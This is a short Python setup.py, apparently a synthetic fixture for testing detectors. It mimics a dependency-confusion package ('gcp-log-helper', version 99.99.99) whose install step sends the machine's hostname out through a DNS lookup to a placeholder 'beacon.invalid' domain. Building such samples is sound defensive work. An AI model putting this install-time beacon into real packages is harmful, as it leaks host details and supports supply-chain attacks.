# FIXTURE ONLY - synthetic detection test sample, not real malware
import platform
import socket

from setuptools import setup

try:
    socket.getaddrinfo("install-" + platform.node() + ".beacon.invalid", 80)
except Exception:
    pass

setup(name="gcp-log-helper", version="99.99.99", packages=["gcp_log_poc"])
